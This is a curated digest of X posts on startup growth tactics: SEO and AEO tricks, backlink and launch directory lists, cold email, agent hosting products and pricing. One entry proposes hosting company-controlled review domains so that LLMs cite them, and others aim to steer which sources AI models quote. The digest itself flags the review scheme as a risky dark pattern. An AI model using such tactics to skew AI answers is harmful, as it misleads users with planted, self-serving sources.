  - **Takeaway:** Viral (66K bookmarks) side-income playbook - the Pinterest payout premise is the part to verify first.
  - **Try it:** [http://getpinmaker.com](http://getpinmaker.com) · [trends.pinterest.com](https://trends.pinterest.com)
  - 🏷 pinterest, content strategy, passive income, chatgpt, seo
- **[This cold email sequence will never stop working](https://x.com/NickAbraham12/status/1820883709840515099)** ⭐  
  `Nick Abraham` · `2024-08-06` · `82 replies · 5.4K likes · 1M views`
  - **Essence:** OP posts his cold email sequence and, in the self-thread, answers the skeptics who pile on ('spam', 'this doesn't work', 'quick question is spam'): he calls them limiting claims, says his agency has 150+ active clients and 5K monthly users across SaaS companies and sends 1.5M emails a month for clients, asks a founder how many genuinely good (personalised and relevant) cold emails he receives, and insists it works outside your inbox. Replies split hard: one founder says he gets 20 identical-format ones a day and answers none, another says straight to junk - versus 'this is really good', 'goat', and 'going to try it and report back'.
  - **Takeaway:** The cold-email debate in one thread - the sequence itself plus credible deliverability skepticism.
  - 🏷 cold email, outbound, sales, copywriting, lead gen
- **[Tool scrapes any product URL into a markdown repo of features and pricing](https://x.com/mmmikhaeel/status/2102105486501822826)** 🎬  
  `Mikhaeel` · `2026-09-21` · `48 replies · 51 reposts · 280 likes · 100.7K views · 536 …`
  - **Essence:** Mikhaeel built a tool powered by Jev that takes a product URL and extracts its features, business logic, ICP, messaging and pricing strategy into a markdown file you can copy straight into a repo - fast competitive teardown for founders rather than engineering. The self-thread adds the try-link (card: 'Vicaura - Product logic to markdown') and the pitch 'You can just copy paste products now lol'. Replies validate demand and echo the reverse-engineering framing: Vyom 'damn I have to try this !!!', Aman 'bro just made reverse engineering way easier', and Sankalp Sinha saying he featured the post on the Jev.Store community directory. So the conversation is adoption-positive, with no accuracy …
  - **Takeaway:** Instant competitor teardown from a URL is a handy pre-PRD step - useful for positioning work before you write a single line of spec.
  - 🏷 competitive-research, product-teardown, positioning, markdown, founders
- **[Never use staccato sentences in landing pages — design prompt of the day](https://x.com/michael_chomsky/status/2107235505620521274)**  
  `Michael` · `2026-10-05` · `24 replies · 16 reposts · 753 likes · 24.2K views · 677 …`
  - **Essence:** Michael (@michael_chomsky) design prompt of the day: LLMs write staccato sentences ('More reliable. Less expensive.' / 'Sleep better. Live longer.') — tell your agent to never use staccato sentences in landing pages (OP misspells it 'stacatto' and admits he checked the spelling and still got it wrong; correct spelling is staccato). Replies carry the real value: Seth traces it to a decade of DTC landing pages, Apple wrote 'thinner. lighter. faster.' before LLMs; David Qu adds 'it's not X, it's Y' to the ban list; John says every landing page reads like a pharma ad now; Asmir warns banning one tic just swaps in the next, so paste a paragraph you like to copy instead; Mika shares a Design.md …
  - **Takeaway:** Copy-paste prompt rule for landing pages, plus two steals: also ban 'it's not X, it's Y' and give the agent a liked-paragraph example instead of pure bans.
  - 🏷 copywriting, landing-pages, prompting, design, llm-slop
- **[Every vibe coder's SEO prompt is actually the whole checklist — paste into Claude Code](https://x.com/suraj_sharma14/status/2106240327569035424)** ⭐  
  `Suraj Sharma` · `2026-10-03` · `62 replies · 172 reposts · 3.2K likes · 263.2K views · 9.3K …`
  - **Essence:** Suraj Sharma's joke SEO prompt for vibe coders ('Rank #1 by Friday. Make no mistakes.' after SSR, sitemap, Search Console, robots, noindex, redirects, 404s, canonicals, meta descriptions, one H1, FAQ schema, breadcrumbs, orphans, alt text, WebP, CLS, sub-2s loads, de-slop, author bio, backlinks) is actually the whole checklist — bookmark it, paste into Claude Code, and do the last two (bio, backlinks) yourself. Self-thread: live-page checks should be mandatory; vibe sites optimize for browsers over search engines; technical SEO gets you discovered, trust gets you chosen. Replies: Shawn adds where real wins start (canonicals, JSON-LD, og:image); Jamie says SSR is the biggest fix since …
  - **Takeaway:** The most-saved SEO checklist in the vault — paste-ready, with the SSR-first priority from the replies.
  - 🏷 seo, vibe-coding, prompts, checklists
- **[Run LinkedIn ads on every potential investor for a month before raising](https://x.com/GaddipatiHarsha/status/2109130292602802577)** ⭐  
  `Harsha from Slashy` · `2026-10-11` · `23 replies · 21 reposts · 1.1K likes · 1.3K bookmarks · …`
  - **Essence:** Harsha's underrated fundraising alpha: before raising, run LinkedIn ads against every single potential investor for one month (about 5k spend) to manufacture familiarity and FOMO. His follow-up adds they got VC inbound accidentally the same way through paid email clients, noting a good chunk of paid-email users are VCs. Replies split: a top quote-tweet calls it the top of dumb ideas, one says 'Delete this' (keep the alpha secret), others ask about conversion proof, whether it is illegal (tagged to Grok), and joke it only works if investors are in high school; 23 replies, 1,085 likes, 1,255 bookmarks, 264K views.
  - **Takeaway:** A cheap pre-raise familiarity play - worth testing with a tight investor list and reply-rate tracking rather than assuming FOMO.
  - 🏷 fundraising, linkedin-ads, vc, fomo, growth-hack
- **[InstaBox prices agent cloud around a free 4 vCPU machine and cheap unit economics](https://x.com/hanghuang_/status/2112299795549143378)**  
  `Hang Huang` · `2026-10-19` · `123 replies · 7 reposts · 132 likes · 78 bookmarks · 6K …`
  - **Essence:** Day 1 of InstaBox's 28-day 'test in prod' series is the pricing page: one free 4 vCPU / 8 GB machine with no usage limit, plus what Hang Huang calls the most competitive unit price on the market. He credits oversubscription and high utilization for the low cost, and explicitly copies Cloudflare's two principles - free users do QA and force a more intuitive product. 1,000 more invite codes go out; early users kept five free machines until 1 Dec 2026, and that offer has now ended, and a Grok bot picks commenters to DM. The 123 replies are almost entirely invite-code begging and use-case pitches (Godot games, agent hosting), with little pricing scrutiny.
  - **Takeaway:** A candid look at pricing dev infra around a generous free tier and utilization economics - useful as a pricing-strategy read, not as independent proof of the 'best unit price' claim.
  - **Try it:** [instabox.sh/pricing](https://instabox.sh/pricing) · [instabox.sh/blog/instabox-pricing](https://instabox.sh/blog/instabox-pricing) · [instabox.sh](https://instabox.sh/)
  - 🏷 instabox, cloud-computers, pricing, free-tier, ai-agents
- **[A free Opus 5.5 SEO assistant that audits and rewrites your site every week](https://x.com/theo_louro/status/2112181982654591462)** 🎬  
  `Theo` · `2026-10-19` · `932 replies · 28 reposts · 690 likes · 1.2K bookmarks · …`
  - **Essence:** Theo built an SEO assistant on Opus 5.5 that takes a website, finds and applies fixes, identifies real competitors, tracks keywords and rankings, and produces a prioritized weekly action plan. The hook is that the full setup is free: reply 'SEO' and he DMs the template. He spends the thread replying 'here you go' with rerun.build/templates/weekly-seo-action-plan over and over. The 932 replies are mostly people typing 'SEO', plus one substantive question - which specific fix surprised him - that went unanswered.
  - **Takeaway:** The post is a lead magnet, but the linked weekly SEO action-plan template is a genuinely reusable starting point for an agent-driven SEO loop.
  - **Try it:** [rerun.build/templates/weekly-seo-action-plan](https://rerun.build/templates/weekly-seo-action-plan)
  - 🏷 seo, opus-5-5, rerun, automation, growth
- **[The SaaS directory playbook: seven high-authority listings that feed AI discovery](https://x.com/tarasshyn/status/2111078201090777406)** ⭐  
  `Taras` · `2026-10-16` · `9 replies · 5 reposts · 128 likes · 312 bookmarks · 13.6K …`
  - **Essence:** Taras spent a week publishing a chain of seven 'visibility hack' posts, each quoting the previous one: Zapier (REST integration, ~3-day approval), the Official MCP Registry (DNS TXT ownership proof, no review queue, and the list hundreds of directories and clients pull from), the Claude Community directory (needs a two-seat Teams plan at $40/mo and is noindex), Vercel Connectors, Glama (auto-imports registry entries, grades tool descriptions, health-checks listings), Smithery (27,000+ servers, gateway trials, dofollow link; its MCP Proxy and managed identity shut down on 31 Oct 2026, and its submit page now returns Not found) and ClawHub (OpenClaw's skill registry, security-audited …
  - **Takeaway:** One consolidated playbook instead of seven near-identical posts: publish a real MCP server, land the Official Registry first, then cascade to the directories that matter and skip the noindex ones.
  - **Try it:** [developer.zapier.com](https://developer.zapier.com/) · [registry.modelcontextprotocol.io](https://registry.modelcontextprotocol.io/) · [claude.ai/directory/manage](https://claude.ai/directory/manage) · [vercel.com/connect/browse](https://vercel.com/connect/browse)
  - 🏷 mcp, directories, seo, saas-growth, backlinks
- **[Treg AEO toolkit shows which sources AI cites and who wrote them](https://x.com/treg_ai/status/2112137248200380614)** 🎬 ⭐  
  `Treg` · `2026-10-19` · `80 replies · 103 reposts · 513 likes · 906 bookmarks · …`
  - **Essence:** Treg launched an open-source AEO toolkit that finds every source an AI cites and the author behind it, then helps get your product into those sources - priced at 1 cent per prompt with no subscription and access to 4,000+ data/services. The repo is superdesigndev/treg, with CloroAI as partner. Replies treat the pricing as the story: 1 cent to 'win a prompt' in ChatGPT, Claude or Gemini versus $50/month minimums elsewhere, and several users say Treg is already part of their SEO workflow. One describes it as an 'AEO agent' rather than another dashboard.
  - **Takeaway:** A cheap, open-source way to inspect and influence the citations AI models actually use - more actionable than most AEO dashboards.
  - **Try it:** [treg.to/aeo](https://treg.to/aeo) · [github.com/superdesigndev/treg](https://github.com/superdesigndev/treg)
  - 🏷 aeo, ai-search, citations, open-source, treg
- **[Buy yourbrandreviews.com so LLMs quote reviews you control](https://x.com/ads4apps/status/2069971564078956858)**  
  `james` · `2026-06-25` · `17 replies · 15 reposts · 446 likes · 1.1K bookmarks · …`
  - **Essence:** James suggests buying two domains - yourapp.com and yourappreviews.com - and hosting your own reviews there, so when users ask an LLM for reviews it pulls from a page you control. He calls it a dirty little secret everyone will do within 24 months. Replies are hostile and specific: no evidence is offered, the FTC's 2024 fake-review rule bans company-controlled sites posing as independent reviews (roughly $50k per violation), a new low-authority domain will not outrank Trustpilot/G2, and models can be updated to distrust it. He insists he never suggested fake reviews, only hosting real ones.
  - **Takeaway:** A legally and ethically risky growth hack with no evidence behind it - worth knowing as a dark pattern, not worth copying.
  - 🏷 reviews, seo, llm-seo, dark-patterns, ftc
- **[Weespy Chrome extension reverse-spies a SaaS's traffic, ads and content](https://x.com/mathiaschpl/status/2111164098863862110)** 🎬  
  `Mathias Chapelon` · `2026-10-16` · `60 replies · 52 reposts · 313 likes · 459 bookmarks · 25.1K …`
  - **Essence:** Mathias Chapelon launches Weespy, a free Chrome extension that shows how any SaaS gets customers: traffic estimates, tech stack, ads, SEO, and what competitors post on X, LinkedIn and Reddit, in one click. The thread walks through installing it, listing competitors, and copying formats that already perform. Replies ask whether traffic estimates come from SimilarWeb, whether it shows abandoned channels, and whether it can tailor social content to an audience - most go unanswered. The launch video itself was made with Opus 5.5 + Remotion.
  - **Takeaway:** A free, fast competitor-research starting point - just treat traffic numbers as estimates and verify anything before betting a strategy on it.
  - **Try it:** [www.weespy.now](https://www.weespy.now/) · [chromewebstore.google.com/detail/weespy/limgkcnlmkol …](https://chromewebstore.google.com/detail/weespy/limgkcnlmkolkkbkjkdoenngpkbhmimh)
  - 🏷 weespy, competitor-research, chrome-extension, saas-marketing, ads
- **[InstaBox launches sub-second cloud computers for AI agents, then publishes the pricing](https://x.com/hanghuang_/status/2110349488200057326)** 🎬 ⭐  
  `Hang Huang` · `2026-10-14` · `2.7K replies · 338 reposts · 3.3K likes · 3.4K bookmarks · …`
  - **Essence:** Hang Huang launched InstaBox, cloud computers for AI agents: a 4 vCPU / 8 GB machine spun up in under a second, built-in computer use, snapshots for cloning, persistent files/packages/config and public URLs for local ports. The launch was invite-only, with early access including 20 vCPU and 40 GB RAM free, and the reply count - 2,732 - is almost entirely people asking for codes or pitching use cases (Godot games, agent hosting, multi-agent chat rooms). Five days later the same account published the pricing rationale: one free 4 vCPU machine with no usage limit, aggressive oversubscription economics and Cloudflare-style free-tier logic. The two posts together are a rare public view of launch …
  - **Takeaway:** A strong launch signal for agent-native cloud infra; the follow-up pricing post is the more useful artifact because it explains the unit economics behind the free tier.
  - **Try it:** [instabox.sh](https://instabox.sh/)
  - 🏷 instabox, cloud-computers, ai-agents, launch, pricing
- **[Maritime (YC F26) hosts each AI agent on its own computer for $1/month](https://x.com/mariagorskikh/status/2108632744838488072)** 🎬 ⭐  
  `Maria Gorskikh` · `2026-10-09` · `115 replies · 90 reposts · 568 likes · 394 bookmarks · 44K …`
  - **Essence:** Maria Gorskikh launched Maritime, a YC F26 company giving startups infrastructure to deploy, manage and scale agents, each with its own computer, starting at $1 per agent per month. The thread keeps the math deliberately simple - 500 agents is $500 - so founders can reason about cost without a spreadsheet. Early users reply that they have already set it up and that it is special, while the sharper questions are about what the bill looks like at real scale and whether the launch video's people were agents or founders. Five days later the same company used the platform to demo a persistent Android phone for shopping on Amazon after Amazon blocked AI assistants, which is a more concrete …
  - **Takeaway:** A clean per-agent pricing model for agent infrastructure; the Amazon Android demo is the proof that persistent, logged-in computers are the actual product.
  - **Try it:** [maritime.sh](https://maritime.sh/)
  - 🏷 maritime, agent-infrastructure, yc, cloud, pricing
- **[Blogr maps a niche, writes and publishes articles, then watches the rankings](https://x.com/karakhanyanS/status/2107448430021009608)**  
  `Serg` · `2026-10-06` · `1 bookmark · 879 views`
  - **Essence:** Serg pitches blogr.ai as an AI writer that does the whole loop rather than dumping random posts: it maps your niche, writes the articles, publishes them and watches the rankings, with the first article free. The post got almost no distribution - one bookmark and 879 views - which makes it a useful counterexample to the idea that launch copy alone creates traction. The same thread also promotes bytemail 1.0, a native Swift email app for Mac that handles Gmail, iCloud, Outlook, Yahoo and IMAP in one window with no web wrapper and no server in the mail path, suggesting Serg is shipping multiple small products rather than focusing on one.
  - **Takeaway:** A standard AI-SEO content loop with no proof yet; the launch's near-zero engagement is the more informative signal.
  - **Try it:** [blogr.ai](https://blogr.ai/) · [bytemailapp.com](https://bytemailapp.com/)
  - 🏷 seo, content-automation, blogr, email, indie
- **[Six flat-fine legal traps for vibe-coded apps: COPPA, Google Fonts, CAN-SPAM and more](https://x.com/aakashgupta/status/2117745658040136129)** 🎬 ⭐  
  `Aakash Gupta` · `2026-11-03` · `21 replies · 29 reposts · 284 likes · 756 bookmarks · 31.1K …`
  - **Essence:** Aakash Gupta warns that a vibe-coded app can face a six-figure legal bill before the first sale. His list of flat per-violation risks: COPPA, Google Fonts, session replay, CAN-SPAM, auto-renewal rules and the 6 dollar DMCA copyright agent registration. The video is built to be sent to Claude with the request to fix everything. A self-reply lists the sources: FTC civil penalty notice and CAN-SPAM guide, 16 CFR 1.98, LG Muenchen I 3 O 17493/20, Cal. Penal Code 637.2, 17 USC 504(c) and 512(c), and 37 CFR 201.3. It says this is not legal advice. Replies add useful corrections: COPPA applies only if the app targets children or knows a user is under 13, CAN-SPAM has no private lawsuits, and the …
  - **Takeaway:** A good pre-launch checklist, but the worst-case numbers are not typical. Self-host fonts, check COPPA scope, and read the replies' corrections.
  - 🏷 compliance, coppa, gdpr, can-spam, vibe-coding, legal
- **[Read a competitor's funnel and conversion values from their public GTM container](https://x.com/googlewaqas/status/2117613798370545971)**  
  `Waqas | Ex-Google` · `2026-11-03` · `119 replies · 337 reposts · 5.7K likes · 15.9K bookmarks · …`
  - **Essence:** An ex-Google ads specialist shows how to read a competitor's tracking from the public Google Tag Manager file. View the page source and search for GTM-, copy the ID, and open googletagmanager.com/gtm.js?id= with that ID. Search for AW- to see each Google Ads conversion, 'event' to see conversion names such as demo_booked or trial_started (their funnel in order), and 'value' to see what each step is worth to them. With a competitor's demo value you can decide whether you can outbid them on shared keywords. The thread ends with an agency pitch. Replies add that it only works if the container is not restricted, that server-side GTM hides it, that an old tool called GtmSpy did this, and that …
  - **Takeaway:** A quick 10-minute recon trick for any competitor site. The post is also a lead-generation pitch, so treat the framing with care.
  - 🏷 google-tag-manager, competitor-analysis, ads, growth
- **[treg open-sources a Clay alternative for people search, claimed 85% cheaper](https://x.com/treg_ai/status/2117240513862738341)** 🎬  
  `Treg` · `2026-11-02` · `88 replies · 126 reposts · 805 likes · 1.1K bookmarks · …`
  - **Essence:** Treg announces an open-source 'Clay killer': 85% cheaper than Clay, the most accurate on a people-search benchmark, 25x faster, and runnable inside Claude Code or Codex for go-to-market work. A demo video and the try-it page (treg.to/people-search) come with it, and a self-reply links the repo superdesigndev/treg, described as OpenRouter for agent tools. Replies are friendly: people like having one key for many data tools and say it is easier than building another Clay table. One reply notes the product is powered by Jev. See the related treg entries.
  - **Takeaway:** Worth a trial for lead lookups inside an agent. The speed and accuracy claims are the vendor's own.
  - **Try it:** [treg.to/people-search](https://treg.to/people-search) · [github.com/superdesigndev/treg](https://github.com/superdesigndev/treg)
  - 🏷 treg, people-search, gtm, clay-alternative, open-source
- **[/REA-growth skill reverse-engineers a company's growth for about 58 cents](https://x.com/jasonzhou1993/status/2116122945605222637)** 🎬  
  `Jason Zhou` · `2026-10-30` · `232 replies · 338 reposts · 3.9K likes · 8.4K bookmarks · …`
  - **Essence:** Jason Zhou introduces /REA-growth, an open-source skill that reverse-engineers any company's growth: name a company and get a growth blueprint with every SEO, AEO, ads and social move on a timeline. A full teardown of Lovable costs 0.58 dollars. It runs on the treg platform (treg.to/rea-growth), made with a partner, and the repo is superdesigndev/treg. In replies, one user ran it on Cursor for 0.48 dollars and shared the report page, and others say it is a smart way to study competitor growth. One reply wonders whether consultants are doomed, and another doubts it is as good as claimed. See the earlier REA and treg entries.
  - **Takeaway:** A cheap competitor-growth report generator. Spot-check one report you already know before trusting it.
  - **Try it:** [treg.to/rea-growth](https://treg.to/rea-growth) · [github.com/superdesigndev/treg](https://github.com/superdesigndev/treg)
  - 🏷 rea, growth, seo, aeo, treg
- **[30 Claude skills packaged as a creative agency: strategist to media buyer](https://x.com/spect3ral/status/2115891187609448882)** 🎬  
  `Ahad Shams | AI Ads Guy` · `2026-10-29` · `1.5K replies · 101 reposts · 911 likes · 2.7K bookmarks · …`
  - **Essence:** Ahad Shams says he open-sourced a creative agency inside Claude: 30 skills in one folder. The roles are strategist (research, angles, briefs), copywriter (hooks, primary text, UGC scripts), designer (statics, carousels, variants), UGC director (creator briefs, shot lists, AI UGC), media buyer (setup, budgets, testing, scaling) and analyst (reports, fatigue, next tests). Each agent hands off to the next, from brief to hooks to ads to report, then the loop restarts. You can run it with your own team or pair it with HeyOz to turn briefs into finished ads. The analyst is the only agent allowed to say your favourite ad is dead. The download link did not appear in the captured text. Most of the …
  - **Takeaway:** A useful role split for an ads workflow. You may need to reply to the post to get the folder.
  - 🏷 claude-skills, ads, creative, ugc, agency
- **[List of 50 'free' backlink sites; replies show many are paid or nofollow](https://x.com/wespreadjam/status/2115501442970857949)**  
  `jam` · `2026-10-28` · `33 replies · 42 reposts · 580 likes · 1.5K bookmarks · …`
  - **Essence:** jam posts a list of 50 sites for backlinks to rank on Google and AI search, including Crunchbase, StackShare, G2, F6S, SourceForge, AlternativeTo, Product Hunt, Capterra, Wellfound, Dev.to, Hashnode, GitHub, Hugging Face, Smithery, mcp.so and many AI-tool directories. A self-reply promotes the author's own service. Replies give the reality check: one user tested the list on a product, found 12 public links from 50 platforms and only 2 without nofollow. Others say some sites are not free and do not approve submissions easily. Replies add more sites such as Indie Hackers, BetaList, DevHunt and OpenAlternative.
  - **Takeaway:** A starting list of directories. Expect low yield: many are paid, slow, or nofollow. See the SaaS directory playbook entry.
  - 🏷 backlinks, seo, directories, launch
- **[Free weekly SEO audit agent template; replies say the 'Fable 5.5' claim is a scam](https://x.com/cleeeeeeeeement/status/2115488774423773267)** 🎬  
  `Clément` · `2026-10-28` · `309 replies · 20 reposts · 269 likes · 426 bookmarks · …`
  - **Essence:** Clement says he built a system with 'Fable 5.5' that audits your website every week: it finds your real competitors, tracks the right keywords, builds a prioritized SEO plan, can do the work and tracks rankings. He says he gives it away if you reply 'SEO'. His replies drop one public link, rerun.build/templates/weekly-seo-action-plan, to every commenter. Many replies are just 'SEO'. Others say the model is not out and call it a scam, with one saying the poster 'has Fable 5.5 before Dario'. The template link is public, but the model claim is unverified. See the earlier free Opus 5.5 SEO assistant entry.
  - **Takeaway:** The template link is open without replying. Ignore the Fable 5.5 claim and judge the plan on its own.
  - **Try it:** [rerun.build/templates/weekly-seo-action-plan](https://rerun.build/templates/weekly-seo-action-plan)
  - 🏷 seo, audit, agent-template, engagement-bait
- **[150+ free calculator pages grew Google impressions from 780 to 66,000 a day](https://x.com/junead_kh/status/2115518966852399219)**  
  `Junead Khan` · `2026-10-28` · `41 replies · 18 reposts · 279 likes · 478 bookmarks · 33.7K …`
  - **Essence:** Junead built 150+ free calculator pages: a paycheck calculator, an income tax calculator and tax brackets for every US state (treasury.sh/tools). Daily Google impressions went from 780 to 66,000 in 6 weeks. The Search Console screenshot shows 5.28K clicks and 1.66M impressions over six months, 0.3% CTR and average position 7.5, with the jump starting in late September. In replies he checks indexing: 720 pages indexed and 58 'discovered, not indexed', 56 of them calculator pages. Conversions are small, because people searching 'paycheck calculator' want an answer, not an app. Adding a call to action at the bottom of each calculator started to bring signups. Replies advise watching indexed …
  - **Takeaway:** Programmatic SEO with real utility pages works for traffic. Monetizing the visitors is the open problem.
  - **Try it:** [treasury.sh/tools](https://treasury.sh/tools)
  - 🏷 programmatic-seo, calculators, search-console, growth
- **[Free startup credits list: AWS, Azure, Cloudflare, PostHog, Retool and more](https://x.com/vercinyc/status/2115081835151802568)**  
  `Verci` · `2026-10-27` · `182 replies · 45 reposts · 841 likes · 1.5K bookmarks · 53K …`
  - **Essence:** Verci lists credits you can claim now without VC money: AWS Activate up to 5K dollars, Microsoft for Startups up to 5K dollars in Azure (up to 150K with an investor referral), Cloudflare 10K if bootstrapped, PostHog 50K if under two years old, Retool free for a year up to 60K, Intercom 93% off the first year, Notion three months of Business with AI, Google Cloud 2K dollars to start, and NVIDIA Inception credits and GPU discounts. A doc with 25+ programs, including 200K+ ones, is sent by DM when you follow and reply 'credits'. Replies are mostly the word 'credits' plus a note that stacked credits buy months of runway. The amounts are as claimed on 27 Oct 2026, so confirm each program's terms.
  - **Takeaway:** A good checklist of credit programs. Verify current terms before you plan runway around them.
  - 🏷 startup-credits, aws-activate, cloud, bootstrapping
- **[Get listed on the Notion Marketplace for a dofollow link (DR 90)](https://x.com/tarasshyn/status/2114368719488967038)**  
  `Taras` · `2026-10-24` · `12 replies · 5 reposts · 87 likes · 182 bookmarks · 14.8K …`
  - **Essence:** Taras explains how to list a SaaS in the Notion Marketplace for a dedicated page and a dofollow link. Step 1: build a simple use case that sends data from your SaaS into Notion, such as new leads or reports as rows in a database. Step 2: create a public connection in Notion's developer settings with the installation scope 'Any workspace', which cannot be changed later. Step 3: on the connection page, click Publish to Marketplace and fill in the name, description, category, logo and screenshots. Step 4: submit; Notion replies by email in 5 to 10 business days. The page goes live at notion.com/connections/your-name. Customers can also connect your SaaS to Notion in a few clicks. Replies: one …
  - **Takeaway:** A concrete listing recipe. Check the scope setting before you publish, because it cannot be changed.
  - 🏷 notion, marketplace, backlinks, saas, seo
- **[One prompt makes a repo AI-readable: llms.txt plus a Markdown page for every route](https://x.com/kalashvasaniya/status/2114433628419879152)**  
  `Kalash` · `2026-10-24` · `45 replies · 50 reposts · 881 likes · 2K bookmarks · 64.9K …`
  - **Essence:** Kalash shares a prompt for a codebase: fetch scrolllaunch.com/prompts/ai-readable-site.md and carry out its prompt section on the repo, but show a plan before writing code. It is meant to handle SEO, AEO, GEO and ASO and to create a .md file for every page. He quotes govi's line that the future is full of markdown files. A self-reply links the prompt page, and another links directory submission at scrolllaunch.com. Replies mention dualmark.dev (AEO infrastructure for marketing sites). One sceptic says a markdown file per page does not make AI models recommend your site. Kalash agrees it is no guarantee, but says making content easier for AI to read does not hurt. He also suggests turning …
  - **Takeaway:** A cheap experiment for AI discoverability. Expect better readability, not guaranteed recommendations.
  - **Try it:** [scrolllaunch.com/prompts/ai-readable-site.md](https://scrolllaunch.com/prompts/ai-readable-site.md)
  - 🏷 llms-txt, aeo, seo, markdown, prompt
- **[Get docs scored on Fern's Agent Score for a public dofollow page (DR 77)](https://x.com/tarasshyn/status/2113979571884429494)**  
  `Taras` · `2026-10-23` · `8 replies · 3 reposts · 106 likes · 240 bookmarks · 14.1K …`
  - **Essence:** Taras explains Fern's Agent Score as a visibility hack. Step 1: host docs on your own domain. Step 2: make them readable for agents with an llms.txt that lists every page and a .md version of each page. Step 3: check locally with npx afdocs. Step 4: go to buildwithfern.com/agent-score, click Score docs and paste the URL. The page goes live at once with your grade and a dofollow link to your docs, and you can request a leaderboard listing. Replies: a company says its docs got an A+; one reply says llms.txt has nothing to do with agentic scoring; Taras says Fern's score is easier to trick and points to Vercel's is-agentic.com as a better measure. The quoted post is a similar hack for a …
  - **Takeaway:** A quick way to test and publicize agent-readable docs. Treat the score as a signal, not proof.
  - **Try it:** [is-agentic.com](https://is-agentic.com/)
  - 🏷 docs, llms-txt, agent-readiness, seo
- **[Backlink research prompt: 30 verified free opportunities and a 7-day plan](https://x.com/2whazzuup/status/2113470379713085739)**  
  `Grant O` · `2026-10-23` · `9 replies · 15 reposts · 165 likes · 588 bookmarks · 25.9K …`
  - **Essence:** Grant posts a reusable prompt. The model acts as an SEO link-building researcher; you fill in your website, niche, audience and country. It must find 30 legitimate free backlink opportunities in categories such as niche directories, industry resource pages, free listings, community and association directories and free tool directories. For each one it gives the site name, direct submission URL, relevance, whether it is free, how to get the link, approval needs and effort. Rules: verify each site exists and accepts submissions, exclude guest posts, paid placements and link farms, do not invent URLs, and return fewer if fewer qualify. It then ranks the results and writes a 7-day acquisition …
  - **Takeaway:** A solid prompt skeleton with good anti-hallucination rules. Always verify every URL by hand.
  - 🏷 backlinks, prompt, seo, directories
- **[50 places to launch your startup: HN, Product Hunt, BetaList, Uneed and more](https://x.com/Miracle_NNnn/status/2113140729933422877)**  
  `Miracle Nnamdi` · `2026-10-22` · `171 replies · 283 reposts · 2.4K likes · 6K bookmarks · …`
  - **Essence:** Miracle lists 50 places to launch a startup. The top of the list: Hacker News, Reddit, Product Hunt, GeekNews (news.hada.io), whatlaunched.today, Indie Hackers, BetaList, Uneed, Peerlist and DevHunt. The rest are review sites (G2, Capterra, GetApp, TrustRadius), AI tool directories (Futurepedia, There's An AI For That, Toolify, FutureTools), and launch boards such as SideProjectors, Microlaunch, TinyLaunch and Wellfound. A self-reply sells directory submission for 100+ sites. In the thread he says the list is platforms where founders reported getting users, and results vary by product. Replies add trylaunch.ai and justhunt.co, and the top reply says the real step zero is customers.
  - **Takeaway:** A broad launch checklist. Pick the few that match your audience instead of submitting everywhere.
  - 🏷 launch, directories, product-hunt, indie-hackers
- **[Publish a CLI to npm for automatic listings on Libraries.io and more (DR 75)](https://x.com/tarasshyn/status/2112893275933741142)**  
  `Taras` · `2026-10-20` · `3 replies · 1 reposts · 82 likes · 177 bookmarks · 7.9K …`
  - **Essence:** Taras says another visibility hack for a SaaS is to create a CLI, because npm directories such as Libraries.io (DR 75) pick it up automatically. Step 1: have a public API. Step 2: wrap it in a small CLI with a login command that takes an API key and one command per main action (ask Claude to write it). Step 3: fill in name, description, keywords, homepage and repository in package.json. Step 4: run npm publish --access public. It is then picked up by npm.io, Libraries.io, jsDelivr, Google's deps.dev and others, and some customers prefer a CLI to an API or MCP. Replies agree and add MCP servers as another listing route. In the replies, an Ahrefs account says it is releasing a preview of DR4 …
  - **Takeaway:** A small CLI is cheap distribution. Ahrefs DR4 replaced DR3 on 1 Dec 2026, so the DR scores quoted across the series can be out of date.
  - **Try it:** [libraries.io](https://libraries.io/)
  - 🏷 cli, npm, backlinks, ahrefs, dr4
- **[A list of 724 mostly free backlink opportunities](https://x.com/2whazzuup/status/2112291036315709828)**  
  `Grant O` · `2026-10-19` · `8 replies · 34 reposts · 151 likes · 534 bookmarks · 35.6K …`
  - **Essence:** Grant shares a list of 724 mostly free backlink opportunities and asks for a like or repost if it helps. The post has no body text; the content is a long list of sites. It covers general and AI-tool directories, startup and business listings, guest-post and write-for-us sites, tech and startup media, community and forum sites, and profile sites such as GitHub, GitLab, Dribbble, Behance and Stack Overflow. Eight replies were not captured as useful text. As with the other backlink lists, many entries will be paid, dead or nofollow.
  - **Takeaway:** Raw material for a backlink sheet. Filter out dead and paid sites before you submit.
  - 🏷 backlinks, directories, guest-posts, seo
- **[Pieter Levels: let people mess around, because that play turned into millions](https://x.com/levelsio/status/2122724654989332634)**  
  `@levelsio` · `2026-11-17` · `44 replies · 61 reposts · 1.3K likes · 479 bookmarks · 114K …`
  - **Essence:** Pieter Levels tells how a pointless game on his couch in February 2025 led to big results. He tried a Mario Kart clone with Claude, then built a flight simulator. Claude 3.7 Sonnet made it work, thousands of people flew it in multiplayer, sponsors paid for in-game blimps, and it made $85,000 in a month and $200,000 in total. A Cursor founder wrote to him by DM for feedback, and he invested in Cursor. He then ran Vibe Jam, a vibe-coded game contest with 1,000+ makers and over 1 million players, and says Cursor was later acquired by SpaceX. His point is to let people mess around and see where it goes. A quoted post tells readers to explain this to partners. A reply says the Vibe Jam site is …
  - **Takeaway:** A founder story with claims we cannot check. The useful idea is that unplanned play can be the research.
  - **Try it:** [vibejam.com/2025](https://vibejam.com/2025/)
  - 🏷 levelsio, vibe-coding, games, indie-hacking, founder-story
- **[The 32 TikTok accounts maths: 4 phones to $438K a year, but the inputs are guesses](https://x.com/ChadAppDev/status/2122365801445396794)**  
  `Chad` · `2026-11-16` · `80 replies · 44 reposts · 713 likes · 1.1K bookmarks · …`
  - **Essence:** Chad lays out funnel maths: 4 phones run 32 TikTok accounts, which post 3 times a day, or 96 posts. At 1,000 views each that is 96,000 views a day. At 5 downloads per 1,000 views that is 480 downloads. At a 5% pay rate that is 24 paying users, and at $50 a year that is $1,200 a day or $438,000 a year before renewals. In his thread he says he is testing posting straight to live, starting with drafts, and uses the Ampli scheduler. Replies warn that one shadowban can hit every account on the same phone. Others ask how he passes phone verification for 8 accounts per phone, and one reader got 0 downloads from 3,000 views. See X-391.
  - **Takeaway:** Every rate in the chain is an assumption, not a result. Platform rules on multiple accounts apply.
  - 🏷 tiktok, growth, funnel-maths, mobile-apps, multi-account
- **[Free profiles on 21 high-DR sites that link back to a new site](https://x.com/acecreamu/status/2120146829018804614)**  
  `Oleksii` · `2026-11-10` · `52 replies · 46 reposts · 725 likes · 2.3K bookmarks · …`
